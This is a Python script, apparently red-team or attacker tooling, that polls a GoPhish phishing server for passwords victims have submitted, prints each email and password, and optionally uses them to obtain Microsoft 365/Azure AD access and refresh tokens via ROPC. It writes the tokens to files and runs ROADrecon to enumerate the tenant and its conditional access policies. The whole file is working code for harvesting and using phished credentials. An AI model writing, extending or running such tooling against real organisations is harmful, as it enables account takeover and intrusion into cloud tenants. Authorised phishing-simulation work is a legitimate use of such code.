#!/usr/bin/python
import argparse
import io
import json
import os
import re
import sys
import tempfile
import ropctool
import requests
import urllib3

from argparse import Namespace
from datetime import datetime
from time import sleep
from dotenv import load_dotenv
from tabulate import tabulate
# i want this to fail at the beginning so it forces you to be in the venv
from roadtools.roadrecon.gather import main as gathermain
from roadtools.roadrecon.plugins.policies import AccessPoliciesPlugin
import roadtools.roadlib.metadef.database as database

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
SEEN = set()


def run_roadrecon_policies(db_path, username):
    """
    Run the roadrecon policies plugin against an existing roadrecon database.
    Produces an HTML report of conditional access policies and named locations.
    """
    caps_file = f"{username}_caps.html"
    try:
        db_url = database.parse_db_argument(db_path)
        session = database.get_session(database.init(dburl=db_url))
        plugin = AccessPoliciesPlugin(session, caps_file)
        print(f"[*] Running roadrecon policies plugin against {db_path}")
        plugin.main(should_print=True)
        print(f"[+] Conditional access policies written to {caps_file}")
    except Exception as e:
        print(f"[!] ROADrecon policies plugin failed: {e}")


def run_roadrecon(token_data, username, db_path=None):
    """
    Run roadrecon gather using a token dict from ropctool.
    Writes token to a temp file and calls gather.main() directly via roadtools lib.
    Then runs the policies plugin to extract conditional access policies.
    """
    if not db_path:
        db_path = f"{username}_roadrecon.db"

    with tempfile.NamedTemporaryFile(mode='w', suffix='.json', delete=False) as tf:
        json.dump(token_data, tf)
        tokenfile = tf.name

    try:
        args = Namespace(
            tokenfile=tokenfile,
            tokens_stdin=False,
            database=db_path,
            tenant=None,
            mfa=False,
            skip_first_phase=False,
            threads=10,
            user_agent=None,
            autotoken=False,
            skip_azure=True,
            evade=False,
        )
        print(f"[*] Running roadrecon gather for {username} -> {db_path}")
        real_stdout = sys.stdout
        buf = io.StringIO()
        sys.stdout = buf
        try:
            gathermain(args)
        finally:
            sys.stdout = real_stdout
        for line in buf.getvalue().splitlines():
            if re.match(r'^(Sleeping because of rate-limit hit|sleep)', line, re.IGNORECASE):
                continue
            print(line)
        print(f"[+] ROADrecon gather complete -- database: {db_path}")
        run_roadrecon_policies(db_path, username)
    except Exception as e:
        print(f"[!] ROADrecon gather failed: {e}")
    finally:
        os.unlink(tokenfile)

def process_ropc_result(result, email, password):
    ret = -1
    if not result:
        # empty dict -- this probably means creds failed
        print("[!] No data returned from ropctool -- probably bad credentials or ROPC not allowed.")
        return ret
    else:
        print("[+] Successful authentication with ropc! ")
        for scope in result.keys():
            print(f"[+] Scope: {scope}")
            token_dict = result.get(scope)
            for token_type in ("access_token", "refresh_token"):
                token = token_dict.get(token_type)
                if not token:
                    continue

                # build file name to save token
                username = email.split("@")[0]
                file_name = f"{username}_{token_type}_{scope}_{datetime.now().strftime('%Y%m%d-%H%M')}.txt"
                with open(file_name, 'w') as outfile:
                    outfile.write(token)
                print(f"[+] Wrote {token_type} to {file_name}")

        # this is kinda dumb, probably a better way to encode the scopes and how they are processed
        if "graph.windows.net" in result.keys() and "graph.microsoft.com" in result.keys():
            # roadrecon + graphrunner case
            ret = 3
        elif "graph.windows.net" in result.keys() and "graph.microsoft.com" not in result.keys():
            # roadrecon case
            ret = 1
        elif "graph.windows.net" not in result.keys() and "graph.microsoft.com" in result.keys():
            # graphrunner case
            ret = 2
        else:
            # neither of these scopes are available - probably shouldn't be here, but fail somehow
            ret = -2

    return ret

def handle_new_creds(email, password, do_ropc):
    """
        Execute actions including the following:
        - run ropctool
        - run follow-up tools based on scopes
    """
    print(f"[+] NEW CREDS: {email}\t{password}")

    # TODO: fire callback functions/actions when new creds come in.
    # ideas: findmeaccess, graphrunner, o365 login workflow? duo push?
    if do_ropc:
        choice = input(f"[**] Run ropctool? (y/N) ")
        if "y" in choice.lower():
            result = ropctool.run(email, password)
            ret_code = process_ropc_result(result, email, password)
            username = email.split("@")[0]

            if ret_code == 1 or ret_code == 3:
                tokens = result["graph.windows.net"]
                choice = input(f"[**] Run roadrecon? (y/N) ")
                if "y" in choice.lower():
                    # TODO: roadrecon gui, custom queries (global admins, etc.)
                    run_roadrecon(tokens, username)

            if ret_code == 2 or ret_code == 3:
                tokens = result["graph.microsoft.com"]
                choice = input(f"[**] Run GraphRunner? (y/N) ")
                if "y" in choice.lower():
                    print("[!] GraphRunner integration not implemented yet, sorry")

def find_active_campaigns(session, api_url, search_term):
    resp = session.get(
        f"{api_url}/api/campaigns/summary"
    )
    resp.raise_for_status()
    return [c for c in resp.json().get("campaigns") if search_term.lower() in c["name"].lower() and c["status"] == "In progress"]

def poll_campaign(session, api_url, campaign_id, do_ropc):
    resp = session.get(f"{api_url}/api/campaigns/{campaign_id}")
    resp.raise_for_status()
    campaign = resp.json()

    timeline = campaign.get("timeline", [])

    new_creds = []
    for event in timeline:
        if event.get("message") != "Submitted Data":
            continue

        email = event.get("email", "unknown")
        timestamp = event.get("time", "")
        key = (campaign_id, email, timestamp)
        if key in SEEN:
            continue
        SEEN.add(key)

        details = json.loads(event.get("details", "{}"))
        payload = details.get("payload", {})
        password = payload.get("password", [""])[0]

        entry = [email, password, timestamp]
        new_creds.append(entry)

        handle_new_creds(email, password, do_ropc)

    # not using tabulate here so that alignment stays consistent between different campaigns
    for email, password, timestamp in new_creds:
        print(f"{email:<40} {password:<30} {timestamp}")

def main(campaign_name, dotenv_path, do_ropc):
    """
        poll gophish api for more creds related to a particular campaign
        - searches by campaign name to get campaign id(s)
        - searches all events for new passwords coming in

        should fire callback functions/tools for when passwords arrive
    """
    load_dotenv(dotenv_path)
    api_key = os.getenv("GOPHISH_API_KEY")
    api_url = os.getenv("GOPHISH_API_URL")

    session = requests.Session()
    session.verify = False
    session.headers.update({"Authorization": f"Bearer {api_key}"})

    print(f"[*] Searching active campaigns with term: '{campaign_name}'...")
    active_campaigns = find_active_campaigns(session, api_url, campaign_name)
    if not active_campaigns:
        print(f"[-] No active campaigns found matching '{campaign_name}' -- exiting.")
        exit()

    table = [[c["id"], c["name"]] for c in active_campaigns]
    print(tabulate(table, headers=["ID", "Campaign Name"], tablefmt="plain"))
    print()

    choice = input("[**] Please enter the IDs that you want to monitor, space-separated: ")
    campaign_ids = [num for num in choice.split()]
    print(f"[*] You selected: {campaign_ids}")

    while True:
        for campaign_id in campaign_ids:
            poll_campaign(session, api_url, campaign_id, do_ropc)
        sleep(3)

if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="GoPhish tool")
    parser.add_argument("-c", "--campaign", required=True, help="Campaign name search term")
    parser.add_argument("--ropc", action="store_true", help="Supply this flag to run ropctool when a new credential comes in")
    parser.add_argument("--dotenv-path", required=False, default="/root/bin/.env", help="Path to .env file")
    args = parser.parse_args()
    campaign_name = args.campaign.lower()
    main(campaign_name, args.dotenv_path, args.ropc)
